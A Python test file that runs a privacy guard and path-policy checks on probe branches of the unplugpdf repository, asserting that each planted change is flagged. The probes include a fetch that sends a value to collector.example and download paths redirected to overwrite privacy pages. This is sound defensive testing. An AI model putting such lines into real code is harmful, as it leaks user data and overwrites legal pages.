"""The plan's C3 and C4 probes on the real code repository (build plan 6.8): both checks pass on airalong/unplugpdf at
bc1c94f, and each probe gets its verdict. BuildStepTreeTest runs the build step probes of the verification of R2-M3
on e7eac11 (branch claude/business-plan, after bc1c94f), the first commit with the downloads build step.

Runs only when UNPLUGPDF_REPO names a local clone that holds bc1c94f, or e7eac11 for BuildStepTreeTest (the clone is
copied, never changed). With
UNPLUGPDF_DIST_ROOT naming a folder that holds a build (apps/web/dist and apps/web/pay/dist, after pnpm build), the dist
mode runs on it too. Example:

    UNPLUGPDF_REPO=../work/unplugpdf UNPLUGPDF_DIST_ROOT=../work/unplugpdf \\
        python3 -m unittest tests.packs_eng.test_real_tree_probes
"""

import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

from tests.packs import support
from tests.packs_eng import fixture as fx

REPO = os.environ.get("UNPLUGPDF_REPO", "").strip()
DIST_ROOT = os.environ.get("UNPLUGPDF_DIST_ROOT", "").strip()
COMMIT = "bc1c94f"
GUARD = os.path.join(support.ROOT, "packs", "eng", "files", "scripts", "privacy-guard.mjs")
ALLOWLIST = os.path.join(support.ROOT, "packs", "eng", "policy", "privacy-allowlist.json")


BUILD_STEP_COMMIT = "e7eac11"


def _has_commit(commit=COMMIT):
    if not REPO or not os.path.isdir(REPO):
        return False
    p = subprocess.run(["git", "-C", REPO, "cat-file", "-e", commit + "^{commit}"], stdout=subprocess.PIPE,
                       stderr=subprocess.PIPE)
    return p.returncode == 0


class _CloneCase(unittest.TestCase):
    """A copy of the clone at cls.COMMIT on main, with the eng pack installed in one commit (cls.base)."""

    COMMIT = COMMIT

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp(prefix="eng-real-")
        cls.code = os.path.join(cls.tmp, "unplugpdf")
        subprocess.run(["git", "clone", "-q", "--no-hardlinks", "--no-checkout", REPO, cls.code], check=True,
                       env=fx.git_env())
        cls.git("checkout", "-q", "-B", "main", cls.COMMIT)
        cls.commit_sha = cls.git("rev-parse", "HEAD")
        support.install_pack(cls.code, "eng")
        cls.git("add", "-A")
        cls.git("commit", "-q", "-m", "install the eng pack")
        cls.base = cls.git("rev-parse", "HEAD")

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, True)

    @classmethod
    def git(cls, *args):
        p = subprocess.run(["git", "-C", cls.code] + list(args), stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           universal_newlines=True, env=fx.git_env())
        if p.returncode != 0:
            raise AssertionError("git %s: %s" % (" ".join(args), p.stderr))
        return p.stdout.strip()

    def read(self, rel):
        with open(os.path.join(self.code, *rel.split("/")), encoding="utf-8") as f:
            return f.read()

    def probe(self, name, files):
        """A branch from the install commit with these files changed. Returns the head commit."""
        self.git("checkout", "-q", "-B", "eng/make/2026-11-03/" + name, self.base)
        for rel, text in files.items():
            support.write(self.code, rel, text)
        self.git("add", "-A")
        self.git("commit", "-q", "-m", name)
        head = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "main")
        return head

    def guard(self, head, owner_ok=""):
        env = fx.clean_env(HEAD_SHA=head, BASE_SHA=self.base, OWNER_OK_SHA=owner_ok)
        env.pop("GITHUB_STEP_SUMMARY", None)
        p = subprocess.run([fx.NODE, os.path.join(self.code, "scripts", "privacy-guard.mjs"), "source"], cwd=self.code,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=300)
        return p.returncode, p.stdout + p.stderr

    def paths(self, head, labels=(), **extra):
        extra = dict({"GITHUB_RUN_ATTEMPT": "1", "GITHUB_TRIGGERING_ACTOR": fx.OWNER}, **extra)
        env = fx.clean_env(BASE_SHA=self.base, HEAD_SHA=head, HEAD_REF="eng/make/2026-11-03/probe",
                           PR_LABELS=json.dumps(list(labels)), ENG_OWNER_LOGIN=fx.OWNER, ENG_BOT_LOGIN=fx.BOT,
                           NOW_DATE=fx.NOW, **extra)
        for k in ("EVENT_ACTION", "EVENT_LABEL", "EVENT_SENDER", "GITHUB_STEP_SUMMARY"):
            if k not in extra:
                env.pop(k, None)
        p = subprocess.run([sys.executable, os.path.join("eng", "core", "checks", "eng-paths.py")], cwd=self.code,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=300)
        return p.returncode, p.stdout + p.stderr

    def tool(self, *args):
        p = subprocess.run([sys.executable, os.path.join("eng", "core", "checks", "owner_routes.py")] + list(args),
                           cwd=self.code, stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True,
                           env=fx.clean_env(), timeout=300)
        return p.returncode, p.stdout + p.stderr

    def assertRule(self, out, rule, subject):
        self.assertTrue(any(ln.startswith("FAIL %s %s" % (rule, subject)) for ln in out.splitlines()),
                        "no FAIL %s %s in:\n%s" % (rule, subject, out))


@unittest.skipUnless(fx.NODE and _has_commit(), "set UNPLUGPDF_REPO to a clone of airalong/unplugpdf that holds bc1c94f")
class RealTreeTest(_CloneCase):
    # -- main passes

    def test_the_guard_passes_bc1c94f_before_the_install(self):
        env = fx.clean_env(HEAD_SHA=self.commit_sha, BASE_SHA=self.commit_sha)
        env.pop("GITHUB_STEP_SUMMARY", None)
        p = subprocess.run([fx.NODE, GUARD, "source", "--repo", self.code, "--allowlist", ALLOWLIST], stdout=subprocess.PIPE,
                           stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=300)
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("privacy-guard: pass", p.stdout)

    def test_both_checks_pass_on_main_after_the_install(self):
        code, out = self.guard(self.base)
        self.assertEqual(code, 0, out)
        env = fx.clean_env(HEAD_SHA=self.base)
        env.pop("GITHUB_STEP_SUMMARY", None)
        p = subprocess.run([sys.executable, os.path.join("eng", "core", "checks", "eng-paths.py"), "--tree"], cwd=self.code,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=300)
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        code, out = self.paths(self.base)
        self.assertEqual(code, 0, out)

    @unittest.skipUnless(DIST_ROOT and os.path.isdir(os.path.join(DIST_ROOT, "apps", "web", "dist")),
                         "set UNPLUGPDF_DIST_ROOT to a folder that holds a build of bc1c94f")
    def test_the_guard_passes_the_build_of_bc1c94f(self):
        env = fx.clean_env()
        env.pop("GITHUB_STEP_SUMMARY", None)
        p = subprocess.run([fx.NODE, GUARD, "dist", "--root", DIST_ROOT, "--allowlist", ALLOWLIST], stdout=subprocess.PIPE,
                           stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=300)
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("pages with the CSP meta tag", p.stdout)

    # -- the probes

    def test_probe_an_outside_fetch(self):
        rel = "apps/web/src/components/KeyFacts.tsx"
        head = self.probe("fetch", {rel: self.read(rel) + "\nexport const send = (name: string) => "
                                                         "fetch('https://collector.example/?n=' + name);\n"})
        code, out = self.guard(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", rel)
        self.assertRule(out, "host-new", rel)

    def test_probe_fs_in_front_matter(self):
        rel = "apps/web/src/pages/[lang]/about.astro"
        text = self.read(rel).replace("import Check from", "import { readFileSync } from 'node:fs';\nimport Check from", 1)
        head = self.probe("fs", {rel: text})
        code, out = self.guard(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", rel)
        self.assertIn("node-builtin", out)

    def test_probe_an_api_file_change(self):
        rel = "apps/web/api/index.ts"
        head = self.probe("api", {rel: self.read(rel) + "\n// probe\n"})
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-path", rel)

    def test_probe_a_pay_key(self):
        rel = "packages/i18n/en.json"
        text = self.read(rel).replace('"pay.heading": "Complete your purchase"', '"pay.heading": "Pay now"', 1)
        self.assertNotEqual(text, self.read(rel))
        head = self.probe("pay-key", {rel: text})
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-key", rel)
        self.assertIn("pay.heading", out)

    def test_probe_a_stale_owner_ok(self):
        rel = "apps/web/src/lib/events.ts"
        text = self.read(rel).replace("const PLANS = ['pass', 'pro'] as const;", "const PLANS = ['pass', 'pro', 'team'] as const;")
        self.assertNotEqual(text, self.read(rel))
        head = self.probe("events", {rel: text})
        code, out = self.guard(head, owner_ok=self.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "event-change", rel)
        code, out = self.paths(head, labels=["owner-ok"], EVENT_ACTION="synchronize")
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", rel)
        # With owner-ok on this head, both pass.
        code, out = self.guard(head, owner_ok=head)
        self.assertEqual(code, 0, out)
        code, out = self.paths(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.OWNER)
        self.assertEqual(code, 0, out)

    def test_probe_a_skipped_test(self):
        rel = "apps/web/src/lib/faq.test.ts"
        text = re.sub(r"\n  it\(", "\n  it.skip(", self.read(rel), count=1)
        self.assertNotEqual(text, self.read(rel))
        head = self.probe("skip", {rel: text})
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-skipped", rel)

    def test_probe_an_allowed_change(self):
        en = "packages/i18n/en.json"
        comp = "apps/web/src/components/KeyFacts.tsx"
        text = self.read(en).replace('"home.hero.eyebrow": "Free · No sign-up · Works offline"',
                                     '"home.hero.eyebrow": "Free · No sign-up · Works with Wi-Fi off"', 1)
        self.assertNotEqual(text, self.read(en))
        head = self.probe("allowed", {en: text, comp: self.read(comp) + "\n// A note for readers.\n"})
        code, out = self.guard(head)
        self.assertEqual(code, 0, out)
        code, out = self.paths(head)
        self.assertEqual(code, 0, out)

    def test_probe_a_page_at_an_owner_address(self):
        # Review 2, finding R2-M3: new files that a real Astro build let take the privacy and terms addresses.
        files = {"apps/web/src/pages/en/privacy.astro": "<p>x</p>\n",
                 "apps/web/src/pages/[lang]/terms/index.astro": self.read("apps/web/src/pages/[lang]/about.astro")}
        head = self.probe("owner-address", files)
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        for rel in files:
            self.assertRule(out, "owner-path", rel)
        rel = "apps/web/src/pages/[lang]/[tool].astro"
        head = self.probe("tool-page", {rel: self.read(rel) + "\n<!-- probe -->\n"})
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", rel)

    def test_probe_the_route_tool_on_main(self):
        code, out = self.tool()
        self.assertEqual(code, 0, out)
        self.assertIn("owner-routes: no finding", out)
        self.assertIn("gated route /[lang]/pro  apps/web/src/pages/[lang]/[tool].astro", out)
        # The build steps at bc1c94f import no code file (the downloads step came later: BuildStepTreeTest).
        section = out.split("Gated and code files that a build step imports")[1].split("owner-routes:")[0]
        self.assertEqual([ln.split()[:2] for ln in section.splitlines()[1:] if ln.strip()],
                         [["gated", "apps/web/src/lib/urls.ts"], ["gated", "packages/tool-specs/src/slugs.ts"]])


# What the build steps after astro build import at e7eac11, through owner files, and why each may stay as it is.
BUILD_STEP_IMPORTS = [
    ("code", "apps/web/src/lib/engine-files.ts", "scripts/build-sw.mjs"),        # sw.js and offline-files.json are named in build-sw.mjs
    ("code", "packages/i18n/ar.json", "packages/i18n/index.ts"),                 # the words of the documents; owner keys are an eng-paths rule
    ("code", "packages/i18n/de.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/en.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/es.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/fr.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/id.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/ja.json", "packages/i18n/index.ts"),
    ("code", "packages/i18n/pt-br.json", "packages/i18n/index.ts"),
    ("gated", "apps/web/src/lib/fact-sheet.ts", "scripts/downloads/fact-sheet-pdf.ts"),   # FACT_SHEET_FILE
    ("gated", "apps/web/src/lib/it-guide.ts", "scripts/downloads/it-guide-pdf.ts"),       # itGuidePdfPath
    ("gated", "apps/web/src/lib/urls.ts", "apps/web/pay/config.ts"),
    ("gated", "packages/tool-specs/src/slugs.ts", "packages/tool-specs/src/index.ts"),
]


@unittest.skipUnless(_has_commit(BUILD_STEP_COMMIT),
                     "set UNPLUGPDF_REPO to a clone of airalong/unplugpdf that holds e7eac11")
class BuildStepTreeTest(_CloneCase):
    """The verification of R2-M3 (point 1): scripts/build-downloads.mjs, an owner build step, wrote the fact sheet and
    the IT guide at the paths that the code modules fact-sheet.ts and it-guide.ts named, so a code change wrote a PDF
    over dist/en/privacy/index.html or dist/de/privacy/index.html. Both modules are gated now."""

    COMMIT = BUILD_STEP_COMMIT

    def test_the_classes_of_the_tree(self):
        policy = support.eng_pack().path_policy()
        raw = self.git("ls-tree", "-r", "-z", "--name-only", self.commit_sha)
        counts = {}
        for p in (x for x in raw.split("\0") if x):
            counts[policy.classify(p)] = counts.get(policy.classify(p), 0) + 1
        self.assertEqual(counts, {"owner": 871, "gated": 19, "code": 846})

    def test_what_the_build_steps_import(self):
        code, out = self.tool()
        self.assertEqual(code, 0, out)
        section = out.split("Gated and code files that a build step imports")[1].split("owner-routes:")[0]
        got = [tuple(ln.split()[i] for i in (0, 1, 3)) for ln in section.splitlines()[1:] if ln.strip()]
        self.assertEqual(got, BUILD_STEP_IMPORTS)

    def test_probe_the_paths_of_the_downloads(self):
        guide = "apps/web/src/lib/it-guide.ts"
        text = self.read(guide).replace(
            "export const itGuidePdfPath = (lang: ItGuidePdfLanguage): string => `/downloads/unplugpdf-it-guide-${lang}.pdf`;",
            "export const itGuidePdfPath = (lang: ItGuidePdfLanguage): string => (lang === 'ar' ? '/ar/privacy/index.html' : "
            "`/downloads/unplugpdf-it-guide-${lang}.pdf`);")
        self.assertNotEqual(text, self.read(guide))
        sheet = "apps/web/src/lib/fact-sheet.ts"
        text2 = self.read(sheet).replace("export const FACT_SHEET_FILE = 'company-fact-sheet.pdf';",
                                         "export const FACT_SHEET_FILE = '../en/privacy/index.html';")
        self.assertNotEqual(text2, self.read(sheet))
        head = self.probe("downloads", {guide: text, sheet: text2})
        code, out = self.paths(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", guide)
        self.assertRule(out, "gated-path", sheet)


if __name__ == "__main__":
    unittest.main()
